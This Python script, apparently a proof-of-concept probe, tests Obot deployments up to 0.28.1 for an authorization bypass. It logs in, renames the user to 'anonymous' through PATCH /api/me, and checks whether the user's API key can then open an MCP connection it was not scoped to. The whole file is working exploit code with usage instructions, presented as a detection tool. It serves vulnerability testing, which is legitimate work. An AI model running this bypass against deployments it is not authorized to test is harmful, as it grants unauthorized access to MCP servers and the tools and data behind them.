# -*- coding: utf-8 -*-
"""obot-sentinel-probe: test whether an Obot deployment authorizes an MCP connection
by a mutable username.

Detection idea
--------------
Obot <= 0.28.1 treats a principal whose username is exactly "anonymous" as
unauthenticated for /mcp-connect. A normal user can rename themself through
PATCH /api/me. Because an API key's principal name is read from users.username on
every request, renaming the key's owner changes the name the authorizer sees
without reissuing the key. The probe compares a target MCP ID before and after the
rename with the same API key.

Usage
-----
Local auth:

    python3 obot_sentinel_probe.py \\
      --base http://127.0.0.1:8080 \\
      --email user@example.com --password '...' \\
      --api-key ok1-... \\
      --target <mcp-id-the-key-cannot-access>

OIDC / external IdP (pass the obot_access_token cookie value):

    python3 obot_sentinel_probe.py \\
      --base https://obot.example.com \\
      --cookie '<obot_access_token>' \\
      --api-key ok1-... \\
      --target <mcp-id-the-key-cannot-access>

Exit codes: 0 = bypass observed, 2 = not observed, 3 = setup error.
"""
import argparse
import json
import sys
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar


class Client:
    def __init__(self, base, cookie=None):
        self.base = base.rstrip("/")
        self.cookie = cookie
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(CookieJar()))

    def call(self, path, payload=None, form=False, method=None, headers=None, key=None):
        data = None
        h = dict(headers or {})
        if payload is not None:
            if form:
                data = urllib.parse.urlencode(payload).encode()
                h.setdefault("Content-Type", "application/x-www-form-urlencoded")
            else:
                data = json.dumps(payload).encode()
                h.setdefault("Content-Type", "application/json")
        req = urllib.request.Request(self.base + path, data=data,
                                     method=method or ("POST" if data else "GET"))
        for k, v in h.items():
            req.add_header(k, v)
        if self.cookie:
            value = self.cookie if self.cookie.startswith("obot_access_token=") else "obot_access_token=" + self.cookie
            req.add_header("Cookie", value)
        if key:
            req.add_header("Authorization", "Bearer " + key)
        try:
            r = self.op.open(req, timeout=20)
            return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def login(self, email, password):
        return self.call("/oauth2/start", {"email": email, "password": password, "rd": "/"},
                         form=True, headers={"Origin": self.base})

    def me(self):
        st, body = self.call("/api/me")
        try:
            return st, json.loads(body)
        except Exception:
            return st, body

    def rename(self, name):
        return self.call("/api/me", {"username": name}, method="PATCH")


def probe_mcp(base, target, key):
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": "initialize",
                       "params": {"protocolVersion": "2025-06-18", "capabilities": {},
                                  "clientInfo": {"name": "obot-sentinel-probe", "version": "1"}}}).encode()
    req = urllib.request.Request(base.rstrip("/") + "/mcp-connect/" + target, data=body, method="POST")
    req.add_header("Authorization", "Bearer " + key)
    req.add_header("Content-Type", "application/json")
    req.add_header("Accept", "application/json, text/event-stream")
    try:
        r = urllib.request.urlopen(req, timeout=20)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser(
        description="Probe Obot <= 0.28.1 for the anonymous-username MCP authorization bypass.")
    ap.add_argument("--base", required=True, help="Obot base URL, e.g. https://obot.example.com")
    ap.add_argument("--email", help="local-auth email (omit when using --cookie)")
    ap.add_argument("--password", help="local-auth password (omit when using --cookie)")
    ap.add_argument("--cookie", help="obot_access_token session cookie value for OIDC deployments")
    ap.add_argument("--api-key", required=True, help="API key owned by the probe user")
    ap.add_argument("--target", required=True, help="MCP ID the key is NOT scoped to")
    ap.add_argument("--sentinel", default="anonymous", help="username to rename to (default: anonymous)")
    ap.add_argument("--restore-name", default=None, help="username to restore after the probe")
    args = ap.parse_args()

    if not args.cookie and (not args.email or not args.password):
        ap.error("--email/--password or --cookie is required")

    c = Client(args.base, args.cookie)
    if not args.cookie:
        c.login(args.email, args.password)
    st, me = c.me()
    if st != 200 or not isinstance(me, dict):
        print("setup error: cannot log in, /api/me ->", st, me)
        return 3
    original = me.get("username")
    print("user:", me.get("id"), original)

    before_status, before_body = probe_mcp(args.base, args.target, args.api_key)
    print("before rename: HTTP", before_status, before_body[:120].replace("\n", " "))

    st, body = c.rename(args.sentinel)
    print("rename ->", args.sentinel, "HTTP", st)
    if st != 200:
        print("rename rejected:", body[:200])
        return 3

    after_status, after_body = probe_mcp(args.base, args.target, args.api_key)
    print("after rename:  HTTP", after_status, after_body[:120].replace("\n", " "))

    restore = args.restore_name or original
    if restore and restore != args.sentinel:
        st, _ = c.rename(restore)
        print("restore %r HTTP %s" % (restore, st))

    bypass = before_status in (401, 403) and after_status == 200
    print("VERDICT:", "BYPASS" if bypass else "not observed")
    return 0 if bypass else 2


if __name__ == "__main__":
    sys.exit(main())
